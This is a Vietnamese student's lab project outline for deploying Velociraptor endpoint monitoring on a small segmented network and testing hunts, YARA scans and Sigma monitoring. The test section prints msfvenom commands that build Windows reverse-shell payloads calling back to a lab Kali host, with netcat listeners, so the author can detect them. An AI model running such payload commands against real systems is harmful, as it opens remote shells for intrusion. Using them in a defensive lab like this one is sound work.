# Đề cương đồ án: triển khai giải pháp Endpoint Protection bằng Velociraptor

Sinh viên: 24521089

Giải pháp chọn: Velociraptor, nền tảng mã nguồn mở cho endpoint monitoring, digital
forensics và cyber response. Bản đọc được trên trang tài liệu lúc viết đề cương này là
0.77.3, trang docs đang treo cảnh báo nâng lên 0.77.3 để vá nhiều CVE của 0.77.2.

Tài liệu gốc: https://docs.velociraptor.app/docs/overview/

### Ý tưởng

Đề yêu cầu năm việc: dựng mô hình mạng doanh nghiệp nhỏ, tìm hiểu tính năng và triển khai,
hiểu nguyên tắc hoạt động, thử nghiệm tính năng, rồi nhìn ra hệ sinh thái quanh giải pháp.
Em chọn Velociraptor vì nó là agent client-server mã nguồn mở chạy được hết trên máy ảo, nên
từng yêu cầu của đề đều kiểm được bằng tool chứ không chỉ đọc tài liệu.

Thứ tự làm của em bám theo một ca điều tra thật: dựng mạng -> cài server và client -> enroll
-> triage một máy -> hunt toàn mạng -> bật monitoring -> cách ly máy nhiễm -> thu thập bằng
chứng -> hậu xử lý trong notebook. Đề cương này ghi sẵn lệnh sẽ chạy và dòng Mong đợi của
từng bước, số liệu thật em điền sau khi chạy trên lab; chỗ nào chưa chạy được em ghi thẳng
là chưa kiểm.

## 1. Thiết kế mô hình mạng doanh nghiệp nhỏ (yêu cầu 1)

### 1.1. Vai trò từng máy

- **FW**: pfSense, bốn interface là WAN, VLAN 10 USER, VLAN 20 SERVER và VLAN 99 MGMT; làm
  NAT ra ngoài và lọc mọi luồng liên vùng.
- **DC01**: Windows Server, AD DS và DNS nội bộ, PC01 với PC02 join domain; cũng là một
  client Velociraptor, và là chỗ em đẩy bộ cài MSI bằng GPO.
- **SRV**: Ubuntu Server chạy Samba làm file server cho người dùng, đồng thời là client
  Linux duy nhất trong mô hình.
- **VELO**: Ubuntu Server chạy server Velociraptor, đặt trong vùng SERVER; tài liệu ghi
  server chỉ được hỗ trợ đầy đủ trên Linux nên em không đặt lên Windows.
- **PC01, PC02**: Windows 10 join domain, Defender bật, đại diện máy người dùng.
- **ADMIN**: máy quản trị ở VLAN 99, là máy duy nhất SSH được vào VELO và mở GUI qua tunnel.
- **KALI**: đặt ở đoạn WAN để giả một máy C2 ngoài internet, không thuộc vùng nội bộ nào.

### 1.2. Dải địa chỉ

- `WAN giả internet 203.0.113.0/24`: KALI và interface WAN của FW.
- `VLAN 10 - USER 192.168.10.0/24`: PC01, PC02.
- `VLAN 20 - SERVER 192.168.20.0/24`: DC01, SRV, VELO.
- `VLAN 99 - MGMT 192.168.99.0/24`: ADMIN.

-> em lấy `203.0.113.0/24` cho đoạn WAN vì đây là dải RFC 5737 dành riêng cho tài liệu, nhìn
vào biết ngay là internet giả và không đụng dải nội bộ nào.

-> bốn dải trên là thiết kế đề xuất, trước khi chạy lệnh có IP em đọc `ip -4 a` trên VELO và
`ipconfig` trên PC01 rồi điền số thật vào báo cáo.

### 1.3. Luồng cho phép qua pfSense

- **USER -> `VELO:8000/tcp`**: allow, đây là cổng Frontend mà client giữ kết nối thường trực
  để chờ task.
- **USER -> DC01**: allow nhóm dịch vụ domain, gồm DNS 53, Kerberos 88, LDAP 389 và SMB 445;
  danh sách port đầy đủ của AD em lấy theo tài liệu Microsoft lúc cấu hình chứ không ghi đoán.
- **USER -> `SRV:445/tcp`**: allow, đây là luồng nghiệp vụ truy cập file server.
- **MGMT -> `VELO:22/tcp`**: allow, để ADMIN mở GUI qua SSH tunnel.
- **USER -> WAN**: allow `80` và `443` cho duyệt web, phần còn lại deny.
- **Mọi chiều khác**: deny và bật log, kể cả chiều từ WAN vào trong.
- `8889` (GUI), `8001` (API gRPC) và `8003` (monitoring) giữ nguyên bind `127.0.0.1`, không
  có rule nào mở ra mạng; tài liệu deployment ghi thẳng "the Velociraptor server should not be
  exposed to the public internet".

=> vì egress chỉ mở 80 và 443, ca 4.2 sẽ chạy hai lượt: payload gọi về `4444` bị pfSense chặn,
payload gọi về `443` thì đi được. Đây là chỗ mô hình mạng và phần thử nghiệm dính vào nhau,
không phải hai phần rời.

### 1.4. Sơ đồ logic của mô hình

**[Sơ đồ logic, không phải lệnh]**
```
                  KALI (C2 giả, 203.0.113.10)
                               |
            [ đoạn WAN giả internet 203.0.113.0/24 ]
                               |
                        +--------------+
                        |  FW pfSense  |
                        +--+-------+---+----+
            VLAN 10        |       |        | VLAN 99
         192.168.10.0/24   |       |        192.168.99.0/24
      +--------------------+       |              |
      |                            |            ADMIN
   PC01 (Win 10, join domain)      |         (SSH tunnel -> GUI 8889)
   PC02 (Win 10, join domain)      |
                                   | VLAN 20
                            192.168.20.0/24
                                   |
                      DC01 (AD DS, DNS nội bộ, client)
                      SRV  (Samba, client Linux)
                      VELO (server Velociraptor, nghe 8000/tcp)

   client -> VELO:8000/tcp  : kết nối thường trực, chờ task
   PC01   -> KALI:443       : phiên reverse shell đi ra WAN, qua rule egress
   ADMIN  -> VELO:22/tcp    : SSH tunnel, GUI chỉ bind loopback
```

![Sơ đồ mô hình mạng doanh nghiệp nhỏ với bốn vùng và server Velociraptor]()
*Hình 1. Sơ đồ mô hình mạng của đồ án.*
-> client nằm ở hai vùng nội bộ khác nhau nhưng cùng đi về một cổng 8000 trên VELO, còn KALI
nằm ngoài WAN nên mọi lưu lượng tới nó phải qua rule egress của pfSense

[DELETE HERE]
Thao tác: vẽ lại khối sơ đồ ở trên bằng draw.io, ghi IP thật của từng máy sau khi đã đặt IP
Chụp: cả sơ đồ, phải đọc được tên vùng, IP từng máy, nhãn cổng 8000 và đường ra KALI
Mong đợi: bốn đoạn mạng tách nhau qua pfSense, chỉ có một mũi đi vào VELO
[END OF DELETE]

### 1.5. Kiểm mạng đã liên thông trước khi cài gì thêm

**[VELO - Ubuntu]**
```bash
ip -4 a                      # đọc IP thật của VELO, điền vào báo cáo
```

**[PC01 - PowerShell admin]**
```powershell
ipconfig
```

**[PC01 - PowerShell admin]**
```powershell
Test-NetConnection -ComputerName <IP DC01> -Port 445      # luồng nghiệp vụ, phải mở
```

**[PC01 - PowerShell admin]**
```powershell
Test-NetConnection -ComputerName <IP VELO> -Port 8000     # chưa cài server thì phải đóng
```

**[PC01 - PowerShell admin]**
```powershell
Test-NetConnection -ComputerName <IP KALI> -Port 4444     # egress 4444 phải bị chặn
```

![Kết quả ip -4 a trên VELO và ba lần Test-NetConnection trên PC01]()
*Hình 2. Kiểm địa chỉ và kiểm đúng ba luồng thiết kế trước khi cài gì.*
-> luồng nghiệp vụ tới DC01 mở, cổng 8000 chưa có service nên đóng, còn 4444 ra WAN bị rule
egress chặn đúng như thiết kế ở mục 1.3

[DELETE HERE]
Chạy: [PFSENSE] tạo đủ các rule ở mục 1.3 trước khi chụp
Thao tác: mở terminal trên VELO chạy lệnh đầu, rồi mở PowerShell admin trên PC01 chạy ba
lệnh sau, gõ từng lệnh một và chờ in xong mới gõ lệnh kế
Chụp: hai cửa sổ, thấy được IP của VELO và ba dòng kết quả TcpTestSucceeded
Mong đợi: 445 True, 8000 False vì chưa có service nghe, 4444 False vì rule egress chặn.
Nếu 8000 True ngay từ đầu thì đang có máy khác giữ IP đó. Nếu 4444 True thì rule egress
chưa áp đúng interface, sửa pfSense rồi chụp lại, vì cả ca 4.2 dựa vào chỗ này
[END OF DELETE]

![Bảng rule firewall của pfSense cho bốn đoạn mạng]()
*Hình 3. Rule trên pfSense mở đúng các luồng đã thiết kế.*
-> có rule cho 8000 vào VELO và 80 với 443 ra WAN, không có rule nào cho 8889 và không có
rule nào cho 4444

[DELETE HERE]
Thao tác: trên ADMIN mở giao diện web pfSense, vào phần rule của interface VLAN 10, đọc đúng
tên tab hiện trên màn hình lúc chụp chứ không ghi theo đoán
Chụp: cả bảng rule của VLAN 10, thấy được destination, port và action của từng dòng
Mong đợi: có dòng allow 8000 tới VELO, dòng allow 80 và 443 ra WAN, dòng deny cuối có bật log
[END OF DELETE]
## 2. Tính năng của Velociraptor và kế hoạch triển khai (yêu cầu 2)

### 2.1. Nhóm tính năng em sẽ dùng trong đồ án

- **Thu thập artifact theo yêu cầu**: chọn một artifact trong GUI, server đẩy VQL xuống một
  client, client tự parse rồi trả về bảng kết quả.
- **Hunt**: thu cùng một artifact trên nhiều máy một lượt, có nhắm theo label và tự nhận
  client mới online trong thời gian hunt còn hiệu lực.
- **Client monitoring**: bảng query event chạy liên tục trên client, mỗi row là một event
  đẩy về server, dùng cho phát hiện thời gian thực.
- **Sigma**: Velociraptor có engine Sigma dựng sẵn qua plugin `sigma()`, bộ rule curated nạp
  bằng artifact `Server.Import.CuratedSigma`.
- **VFS và File acquisition**: xem cây file của endpoint từ GUI rồi tải file về server làm
  bằng chứng.
- **Client shell commands**: chạy lệnh trên endpoint từ GUI, có ghi audit.
- **Host quarantine**: cách ly máy khỏi mạng nhưng vẫn giữ đường về server để điều tra tiếp.
- **Notebook**: hậu xử lý kết quả bằng VQL ngay trên server, mỗi hunt có một notebook riêng.
- **Offline collector**: binary cấu hình sẵn, thu artifact vào file ZIP mã hoá cho máy không
  cài được client.
- **Label và metadata**: gắn nhãn client để nhắm hunt và nhắm bảng monitoring.
- **Kiểm soát tài nguyên và an toàn**: giới hạn CPU cho mỗi lần thu thập, audit, 2FA.

### 2.2. Dựng server Velociraptor trên Ubuntu

**Tải binary và sinh cấu hình**

**[VELO - Ubuntu]**
```bash
mkdir -p ~/velociraptor_setup && cd ~/velociraptor_setup
wget -O velociraptor <link bản mới nhất trên trang Downloads>
chmod +x velociraptor
./velociraptor version                      # đọc đúng version vừa tải, điền vào báo cáo
```

**[VELO - Ubuntu]**
```bash
./velociraptor config generate -i           # chế độ hỏi đáp
```

Các câu hỏi của `config generate -i` và lựa chọn của em:

- **Deployment Type**: `Self Signed SSL`, client sẽ xác thực server bằng CA nội bộ của
  Velociraptor.
- **Public DNS name**: điền IP của VELO trong vùng SERVER, vì client dùng đúng chuỗi này để
  gọi về.
- **Admin user**: tạo một user để đăng nhập GUI.
- **Output**: `server.config.yaml`.

**Mở Frontend cho client trong LAN**

Mặc định cả `Frontend` và `GUI` bind `127.0.0.1`. Em sửa `Frontend.bind_address` thành
`0.0.0.0` và giữ `GUI.bind_address` ở `127.0.0.1`.

**[VELO - Ubuntu]**
```bash
grep -n -A6 -e '^Frontend:' -e '^GUI:' server.config.yaml   # đọc lại đúng hai chỗ vừa sửa
```

**Đóng gói rồi cài thành service**

**[VELO - Ubuntu]**
```bash
./velociraptor debian server --config ./server.config.yaml
```

**[VELO - Ubuntu]**
```bash
sudo dpkg -i velociraptor_server_*.deb
```

Nếu `dpkg` báo thiếu dependency và phải dùng `apt`, đọc dòng `Remove:` trong phần đề xuất
của apt trước khi gõ `Y`, vì apt có thể đề nghị xoá gói khác để thoả dependency.

**Kiểm server thật sự đang chạy**

**[VELO - Ubuntu]**
```bash
systemctl status velociraptor_server.service --no-pager
```

**[VELO - Ubuntu]**
```bash
nc -vz 127.0.0.1 8889      # GUI
nc -vz 127.0.0.1 8000      # Frontend
```

![Trạng thái service velociraptor_server và kết quả nc tới hai cổng]()
*Hình 4. Server Velociraptor đã chạy và đang nghe hai cổng.*
-> service `velociraptor_server.service` ở trạng thái active (running), hai cổng 8889 và
8000 đều mở

[DELETE HERE]
Thao tác: trên VELO chạy lệnh systemctl trước, chụp xong mới chạy hai lệnh nc, gõ từng lệnh
Chụp: cả cửa sổ, từ dòng active của systemctl tới hết hai dòng kết quả nc
Mong đợi: active (running) và hai dòng succeeded. Nếu service fail thì đọc
`journalctl -u velociraptor_server -n 30 --no-pager`, lỗi hay gặp là sai cú pháp YAML sau
khi sửa tay bind_address. Nếu 8000 đóng mà 8889 mở thì chỗ sửa bind_address chưa có hiệu lực,
phải restart service
[END OF DELETE]

**Mở GUI từ máy quản trị qua SSH tunnel**

**[ADMIN - terminal]**
```bash
ssh -L 8889:127.0.0.1:8889 <user>@<IP VELO>
```

![Trang đăng nhập và màn hình Welcome của GUI Velociraptor]()
*Hình 5. Đăng nhập GUI qua SSH tunnel từ máy quản trị.*
-> GUI mở được ở `https://127.0.0.1:8889` trên ADMIN trong khi cổng 8889 không mở ra mạng

[DELETE HERE]
Thao tác: giữ phiên ssh ở trên, mở trình duyệt trên ADMIN vào https://127.0.0.1:8889, đăng
nhập bằng user admin đã tạo lúc config generate
Chụp: cửa sổ trình duyệt, thấy được thanh địa chỉ 127.0.0.1:8889 và màn hình sau đăng nhập
Mong đợi: trình duyệt cảnh báo cert không tin cậy vì đang dùng self signed, phải bấm tiếp
tục; nếu trang trắng hoặc refused thì kiểm phiên ssh còn sống không và service có chạy không
[END OF DELETE]

### 2.3. Nạp thêm artifact và sinh bộ cài MSI cho Windows

Hai việc này làm trong GUI, em ghi theo đúng thứ tự tài liệu quickstart:

- Ở màn hình Welcome bấm **Import Extra Artifacts**, nó chạy artifact
  `Server.Import.Extras`, bấm **Launch** rồi đọc tab **Results** và **Log**.
- Vào **Server Artifacts** ở sidebar, tìm `Server.Utils.CreateMSI`, bấm **Launch**, rồi tải
  file MSI ở tab **Uploaded Files**. Bản 32-bit là tuỳ chọn, em chỉ cần bản 64-bit.

![Artifact Server.Utils.CreateMSI đã chạy xong và tab Uploaded Files có file MSI]()
*Hình 6. Sinh bộ cài MSI cho client Windows ngay từ server.*
-> MSI được repack kèm cấu hình của deployment này, nên client cài từ nó biết đường về đúng
server

[DELETE HERE]
Thao tác: trong GUI chọn Server Artifacts ở sidebar, tìm Server.Utils.CreateMSI, Launch, chờ
hết rồi mở tab Uploaded Files; tên tab đọc đúng theo chữ hiện trên màn hình lúc làm
Chụp: cửa sổ GUI, thấy được tên artifact và dòng file MSI tải về được
Mong đợi: trạng thái collection là finished và có ít nhất một file MSI. Nếu Log báo không
tải được binary từ GitHub thì VELO đang không ra được internet, phải upload binary tay
[END OF DELETE]

### 2.4. Cài client tay lên PC01 và DC01

Hai máy này em cài tay bằng `msiexec` để có mốc so sánh với đường đẩy bằng GPO ở mục 2.5.

**[PC01 - PowerShell admin]**
```powershell
msiexec /i .\<tên file MSI tải từ GUI> /quiet
```

**[PC01 - PowerShell admin]**
```powershell
Get-Service *elociraptor* | Format-List Name, DisplayName, Status
```

Tài liệu gọi dịch vụ này là "Velociraptor Service", em không ghi cứng tên service mà đọc ra
từ `Get-Service` rồi điền vào báo cáo.

Trên DC01 em chạy lại đúng hai lệnh trên, vì DC01 cũng là một endpoint cần được bảo vệ chứ
không phải chỉ là hạ tầng đỡ cho domain.

![Trạng thái dịch vụ Velociraptor trên PC01 sau khi cài MSI]()
*Hình 7. Client Velociraptor đã chạy thành service trên PC01.*
-> dịch vụ ở trạng thái Running, đây là điều kiện để client giữ kết nối tới cổng 8000

[DELETE HERE]
Thao tác: copy file MSI sang PC01, mở PowerShell admin đúng thư mục chứa file, chạy msiexec
trước, chờ xong mới chạy Get-Service
Chụp: cả cửa sổ, thấy được dòng lệnh msiexec và khối kết quả Get-Service
Mong đợi: Status Running. Nếu Get-Service không ra dòng nào thì MSI chưa cài được, chạy lại
msiexec không có /quiet để đọc hộp thoại lỗi
[END OF DELETE]

### 2.5. Đẩy bộ cài MSI cho PC02 bằng GPO từ DC01

Mục tiêu: ở doanh nghiệp không ai đi cài tay từng máy, nên em dùng luôn hạ tầng domain đang
có để đẩy agent, đây là phần triển khai diện rộng của yêu cầu 2.

**[DC01 - PowerShell admin]**
```powershell
New-Item -ItemType Directory -Path C:\velo_share
```

**[DC01 - PowerShell admin]**
```powershell
New-SmbShare -Name velo -Path C:\velo_share -ReadAccess 'Domain Computers'
```

**[DC01 - PowerShell admin]**
```powershell
Get-SmbShare -Name velo | Format-List Name, Path    # đọc lại share vừa tạo
```

Copy file MSI vào `C:\velo_share` rồi tạo GPO:

- Mở **Group Policy Management** trên DC01, tạo một GPO mới và link vào OU chứa PC02.
- Vào `Computer Configuration -> Policies -> Software Settings -> Software installation`, thêm
  một package mới trỏ tới đường dẫn UNC `\\DC01\velo\<tên MSI>`, chọn kiểu **Assigned**.
- Đường dẫn phải là UNC chứ không phải `C:\`, vì máy đích đọc file bằng account máy của nó.
- Tên các mục trong Group Policy Management em ghi theo bản Windows Server đang dùng; lệch chữ
  nào thì em sửa theo đúng chữ trên màn hình chứ không giữ theo đề cương.

**[PC02 - PowerShell admin]**
```powershell
gpupdate /force
```

-> package kiểu Assigned cài lúc máy khởi động, nên sau `gpupdate /force` em restart PC02 rồi
mới kiểm service.

**[PC02 - PowerShell admin]**
```powershell
Get-Service *elociraptor* | Format-List Name, DisplayName, Status
```

![Dịch vụ Velociraptor trên PC02 sau khi GPO đẩy bộ cài xuống]()
*Hình 8. Agent tới PC02 bằng GPO, không ai gõ lệnh trên máy đó.*
-> PC02 có service ở trạng thái Running trong khi em chưa chạy `msiexec` trên nó, nghĩa là
đường triển khai diện rộng chạy được

[DELETE HERE]
Chạy: [DC01] tạo share, copy MSI vào share, tạo và link GPO trước
Thao tác: trên PC02 chạy gpupdate /force, restart máy, đăng nhập lại rồi chạy Get-Service
Chụp: cả cửa sổ PowerShell trên PC02, thấy được khối kết quả Get-Service
Mong đợi: Status Running. Nếu chưa có service thì chạy `gpresult /r` trên PC02 xem GPO có
nằm trong danh sách đã áp không, rồi mở Event Viewer phần Application đọc log MsiInstaller;
hai chỗ hay sai là OU link không chứa PC02 và share không cho Domain Computers quyền đọc
[END OF DELETE]

### 2.6. Cài client cho máy Linux và xác nhận cả bốn máy đã enroll

**[VELO - Ubuntu]**
```bash
./velociraptor --config server.config.yaml config client > client.config.yaml
```

**[VELO - Ubuntu]**
```bash
./velociraptor --help-long | grep -i -A3 'debian'   # kiểm có lệnh đóng gói client deb không
```

Em chưa chạy hai lệnh trên nên chưa kiểm được: lệnh sinh cấu hình client và lệnh đóng gói
`debian client` em sẽ xác nhận bằng `--help-long` trước khi dùng, nếu bản này không có thì
em chạy client bằng cách cài service từ binary với file `client.config.yaml`.

**[SRV - Ubuntu]**
```bash
systemctl list-units | grep -i veloci       # đọc đúng tên unit của client, không đoán
```

![Danh sách client trong GUI với PC01, PC02, DC01 và SRV]()
*Hình 9. Bốn endpoint đã enroll về server.*
-> cột hệ điều hành cho thấy có cả client Windows và client Linux trong cùng một deployment

[DELETE HERE]
Thao tác: trong GUI dùng ô tìm client, tìm theo `all` hoặc theo hostname, để ra danh sách
Chụp: cả bảng danh sách client, thấy được hostname và client id của bốn máy
Mong đợi: bốn dòng, máy nào mới bật thì last seen gần hiện tại. Nếu thiếu một máy thì kiểm
`Test-NetConnection <IP VELO> -Port 8000` trên chính máy đó trước khi nghĩ tới lỗi cấu hình
[END OF DELETE]

## 3. Nguyên tắc hoạt động của giải pháp (yêu cầu 3)

### 3.1. Một lần thu thập artifact đi qua những gì

- Client chạy như một service, giữ kết nối thường trực tới Frontend cổng 8000 và chờ task,
  nên admin bấm thu thập là có việc chạy ngay chứ không phải chờ chu kỳ quét.
- Admin chọn artifact trong GUI, server xếp task cho đúng client id đó.
- Client nhận VQL của artifact, chạy và **tự parse ngay trên endpoint**, chỉ trả về các row
  kết quả.
- Server ghi kết quả vào datastore rồi GUI đọc ra bảng, hoặc notebook đọc ra để lọc tiếp.

=> triết lý của Velociraptor là coi endpoint là nguồn sự thật: thay vì hút hết log về server
rồi mới lọc, nó đẩy câu query có đích xuống endpoint và chỉ lấy phần có giá trị. Đây là lý do
cùng một hạ tầng vừa làm được triage nhanh vừa không ngập dữ liệu.

### 3.2. Monitoring chạy khác thu thập ở chỗ nào

- Client chạy song song một tập VQL event query gọi là **client monitoring table**, server
  sync bảng này mỗi khi nó đổi.
- Client lưu bảng vào file **writeback**, nên các query đó tự chạy lại từ lúc máy boot, không
  cần admin bấm.
- Event query **không kết thúc**: mỗi row nó sinh ra là một event, client stream dần về
  server.
- Client offline thì row xếp vào file buffer cục bộ (`Client.local_buffer`) và gửi bù khi nối
  lại được.
- Client giữ row trong RAM mặc định 120 giây rồi mới gửi cả lô, nên một event mới có thể tới
  server chậm khoảng hai phút.
- Artifact event gán vào label group `All` thì áp cho mọi client, còn gán theo label thì chỉ
  máy có label đó chạy; gắn hoặc bỏ label là bảng query của máy đó đổi theo ngay.

=> con số 120 giây là thứ em phải nhớ lúc thử nghiệm: chạy payload xong mà mở bảng event
ngay chưa thấy gì thì chưa được kết luận là không phát hiện, phải chờ qua một lô gửi.

### 3.3. Vì sao client của deployment khác không nói chuyện được với server này

- File cấu hình sinh ra là riêng của mỗi deployment, nó chứa key material; client cài từ MSI
  của deployment khác sẽ không kết nối được vào server này.
- Ở chế độ Self Signed SSL, client bật `use_self_signed_ssl: true` và xác thực server bằng CA
  nội bộ của Velociraptor, không phụ thuộc CA công cộng.
- Muốn dùng cert thật thì khai `tls_certificate_filename` và tắt `use_self_signed_ssl`, còn
  chế độ Let's Encrypt thì GUI tự bind `0.0.0.0:443` và bỏ qua `bind_port`.

### 3.4. Dữ liệu nằm ở đâu

- Velociraptor không dùng database ngoài, toàn bộ dữ liệu là file và thư mục thường trên
  server.
- `location` giữ file nhỏ, `filestore_directory` giữ kết quả lớn và file upload, hai đường
  dẫn này có thể trỏ cùng một chỗ.
- Vì chỉ là file nên datastore đặt được trên NFS, Amazon EFS hay Google Filestore khi cần
  nhiều frontend.

### 3.5. Những chốt an toàn khi vận hành

- Mỗi lần thu thập có hạn mức tài nguyên, giới hạn CPU để không làm máy người dùng treo.
- Hunt mặc định hết hạn sau một tuần, mỗi client chỉ nhận một hunt đúng một lần, nên không
  sợ thu trùng.
- Hunt tạo ra ở trạng thái `Paused`, phải bấm chạy mới chạy, và không bao giờ có trạng thái
  hoàn thành vì client online muộn vẫn được nhận.
- Có audit và 2FA cho GUI, output máy đọc được, và API gRPC cho phần tự động hoá.

## 4. Thử nghiệm các tính năng (yêu cầu 4)

Tám ca dưới đây xếp theo thứ tự một ca ứng cứu thật. Mẫu dùng để thử là payload reverse shell
em tự sinh bằng `msfvenom` trên KALI, không dùng mã độc thật; rule YARA trong ca 3 và ca 4
em viết theo một chuỗi byte của chính payload đó.

Defender đang bật trên PC01 nên payload có thể bị xoá trước khi em kịp thu thập. Nếu gặp,
em thêm thư mục lab vào exclusion của Defender rồi **ghi rõ trong báo cáo là đã thêm**, vì
nếu không ghi thì phần sau sẽ đọc như là Velociraptor không thấy gì.

### 4.1. Enroll và interrogate một client

Mục tiêu: xác nhận server điều khiển được client và lấy được thông tin nền của máy.

Thao tác: trong GUI chọn client PC01, thu thập artifact `Generic.Client.Info`.

![Kết quả artifact Generic.Client.Info của PC01]()
*Hình 10. Thông tin nền của client sau khi interrogate.*
-> bảng kết quả có hostname, OS và phiên bản agent, nghĩa là đường task và đường trả kết quả
đều thông

[DELETE HERE]
Thao tác: GUI -> chọn client PC01 -> thu thập artifact, tìm `Generic.Client.Info`, Launch,
chờ trạng thái xong rồi mở tab kết quả
Chụp: cửa sổ GUI, thấy được tên artifact và vài dòng đầu của bảng kết quả
Mong đợi: trạng thái finished. Nếu đứng ở trạng thái chờ thì client đang offline, kiểm
Get-Service trên PC01 trước
[END OF DELETE]

### 4.2. Triage máy nghi nhiễm: tiến trình và kết nối đang mở

Mục tiêu: thấy dấu vết của một phiên reverse shell đang chạy, và kiểm luôn rule egress ở mục
1.3 có thật sự chặn không.

**Lượt 1: payload gọi về cổng 4444**

**[Kali]** - cần `metasploit-framework`, kiểm bằng `which msfvenom`
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP KALI> LPORT=4444 -f exe -o /tmp/lab/rs4444.exe
```

**[Kali - terminal 1]**
```bash
sudo nc -lvnp 4444
```

**[PC01 - PowerShell admin]**
```powershell
.\rs4444.exe
```

Trong lúc payload còn đang thử kết nối, em thu thập `Windows.Network.Netstat` trên PC01.

![Netstat trên PC01 lúc payload gọi về 4444 và listener trên KALI chưa nhận được gì]()
*Hình 11. Kết nối ra cổng 4444 không ra khỏi được pfSense.*
-> Netstat có dòng tới IP KALI cổng 4444 nhưng không ở trạng thái ESTABLISHED, còn listener
trên KALI không nhận phiên nào, khớp với rule egress chỉ mở 80 và 443

[DELETE HERE]
Chạy: [KALI] sinh payload và mở listener trước, [PC01] copy payload sang rồi chạy
Thao tác: chạy payload trên PC01 rồi sang GUI thu thập Windows.Network.Netstat ngay, đừng chờ
lâu vì tiến trình payload có thể tự thoát khi kết nối thất bại
Chụp: hai cửa sổ, bảng Netstat trong GUI và cửa sổ nc trên KALI
Mong đợi: trạng thái SYN_SENT hoặc không có dòng nào ESTABLISHED, nc không in dòng connect.
Nếu nc nhận được shell thì rule egress chưa áp đúng interface, quay lại Hình 3 sửa pfSense
trước khi viết tiếp, vì cả lập luận của mục này dựa vào chỗ đó
[END OF DELETE]

**Lượt 2: payload gọi về cổng 443, đi lẫn vào luồng web được cho phép**

**[Kali]**
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP KALI> LPORT=443 -f exe -o /tmp/lab/rs443.exe
```

**[Kali - terminal 1]**
```bash
sudo nc -lvnp 443
```

**[PC01 - PowerShell admin]**
```powershell
.\rs443.exe
```

Sau khi KALI nhận được shell, em thu thập trên PC01 hai artifact: `Windows.System.Pslist` với
`ProcessRegex` lọc theo tên file payload, và `Windows.Network.Netstat`.

![Kết quả Pslist và Netstat trên PC01 trong lúc phiên reverse shell còn mở]()
*Hình 12. Velociraptor thấy tiến trình payload và kết nối ra cổng 443.*
-> `Windows.Network.Netstat` cho một dòng ESTABLISHED tới IP KALI cổng 443, cột tên tiến
trình trùng với dòng trong `Windows.System.Pslist`

=> pfSense chặn theo port nên payload chỉ cần đổi sang 443 là ra được, phần bù lại là
Velociraptor chỉ ra được tiến trình nào đang giữ kết nối đó. Đây là lý do em đặt KALI ngoài
WAN chứ không đặt trong vùng USER.

[DELETE HERE]
Chạy: [KALI] sinh payload 443 và mở listener 443 (cần sudo vì port dưới 1024)
Thao tác: giữ phiên shell còn mở, sang GUI thu thập lần lượt hai artifact trên client PC01,
mở tab kết quả của từng cái
Chụp: hai ảnh hoặc một ảnh ghép, phải đọc được cột remote port 443 và tên tiến trình
Mong đợi: có dòng ESTABLISHED tới IP KALI. Nếu Netstat không thấy dòng nào thì phiên đã chết,
kiểm cửa sổ nc còn giữ shell không. Nếu payload bị Defender xoá ngay lúc chạy thì xem lại
phần exclusion ở đầu mục 4
[END OF DELETE]

### 4.3. Hunt toàn mạng tìm file theo rule YARA

Mục tiêu: thử tính năng hunt, tức là cùng một câu hỏi hỏi mọi máy một lượt.

Thao tác: rải payload vào thư mục lab trên PC01, PC02 và DC01, rồi tạo hunt với artifact
`Windows.Search.FileFinder`, khai `Glob` trỏ vào thư mục người dùng, `YaraRule` là rule bắt
chuỗi byte của payload, bật `Calculate_Hash`.

- Hunt tạo ra ở trạng thái `Paused`, phải bấm chạy.
- Tài liệu nhắc `Windows.Search.FileFinder` đọc toàn bộ nội dung file khi dùng YARA, nên nên
  giới hạn tốc độ khoảng 20-50 ops mỗi giây.

![Kết quả hunt FileFinder trên các client và số máy có hit]()
*Hình 13. Một hunt tìm cùng một file trên nhiều endpoint.*
-> cùng một hash xuất hiện trên ba máy khác nhau, đây là thứ thu thập lẻ từng máy không
thấy được

[DELETE HERE]
Thao tác: GUI -> Hunt Manager -> New Hunt, điền mô tả, chọn artifact Windows.Search.FileFinder,
khai Glob và YaraRule, Launch Hunt, rồi bấm chạy hunt
Chụp: trang hunt, thấy được cột số client đã thu thập và bảng kết quả có đường dẫn file
Mong đợi: ít nhất ba client có hit. Nếu hunt chạy mà không client nào nhận thì kiểm điều
kiện nhắm label của hunt. Nếu không có hit nào thì thử lại rule YARA bằng một lần thu thập
lẻ trên PC01 để biết lỗi ở rule hay ở hunt
[END OF DELETE]

### 4.4. Quét YARA trong bộ nhớ tiến trình

Mục tiêu: thử phần nhìn vào dữ liệu bay hơi, thứ mà quét file trên đĩa không thấy.

Thao tác: trong lúc phiên reverse shell còn mở, thu thập `Windows.Detection.Yara.Process`
trên PC01, khai `ProcessRegex` theo tên tiến trình payload và `YaraRule` là rule của em; để
`UploadHits` tắt ở lần đầu cho nhẹ.

![Kết quả quét YARA trong memory của tiến trình payload]()
*Hình 14. YARA hit trong bộ nhớ tiến trình đang chạy.*
-> hit nằm trong vùng memory của tiến trình payload, khác với ca 4.3 là hit trên file ở đĩa

[DELETE HERE]
Thao tác: giữ phiên shell, GUI -> client PC01 -> thu thập Windows.Detection.Yara.Process,
khai ProcessRegex và YaraRule
Chụp: bảng kết quả, thấy được tên tiến trình, PID và chuỗi hit
Mong đợi: ít nhất một dòng hit. Mặc định artifact chỉ trả một hit mỗi lần quét (NumberOfHits),
nên ra đúng một dòng vẫn là bình thường, không phải lỗi
[END OF DELETE]

### 4.5. Bật monitoring thời gian thực và nạp bộ rule Sigma

Mục tiêu: chuyển từ hỏi khi cần sang theo dõi liên tục.

Thao tác gồm hai phần:

- Vào **Client Events** ở sidebar, bấm **Update client monitoring table**, chọn artifact
  `Windows.ETW.DNS` và gán vào label group `All`. Picker chỉ hiện artifact có
  `type: CLIENT_EVENT`.
- Chạy artifact `Server.Import.CuratedSigma` trên server để nạp bộ rule Sigma curated, sau
  đó bật một artifact monitoring dùng engine Sigma, ví dụ `Windows.Hayabusa.Monitoring` mà
  tài liệu vẫn dẫn làm ví dụ Sigma trực tiếp.

Trên PC01 em tạo một lượt truy vấn DNS tới một tên miền em tự chọn để có event đối chiếu.

**[PC01 - PowerShell admin]**
```powershell
Resolve-DnsName <tên miền em tự chọn>
```

![Bảng event ETW DNS trên server với dòng truy vấn vừa tạo]()
*Hình 15. Event DNS từ endpoint về tới server.*
-> dòng event chứa đúng tên miền em vừa tra, và nó tới server sau khi client gửi hết lô, tức
là có thể chậm tới khoảng hai phút

[DELETE HERE]
